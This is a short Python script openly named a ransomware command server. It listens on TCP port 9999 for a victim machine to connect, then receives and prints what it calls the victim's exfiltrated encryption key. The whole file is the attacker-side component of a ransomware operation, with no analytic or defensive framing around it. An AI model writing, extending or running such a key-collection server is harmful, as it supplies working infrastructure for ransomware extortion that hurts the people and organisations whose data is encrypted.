import socket

def start_ransom_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("0.0.0.0", 9999))
    server.listen(1)
    print("[*] Ransomware Command Server waiting for victim encryption keys on port 9999...")

    conn, addr = server.accept()
    print(f"[!] Target checked in from: {addr}")

    exfiltrated_key = conn.recv(1024).decode('utf-8')
    print(f"[🔑 EXFILTRATED KEY RECEIVED]: {exfiltrated_key}")
    conn.close()

if __name__ == "__main__":
    start_ransom_server()
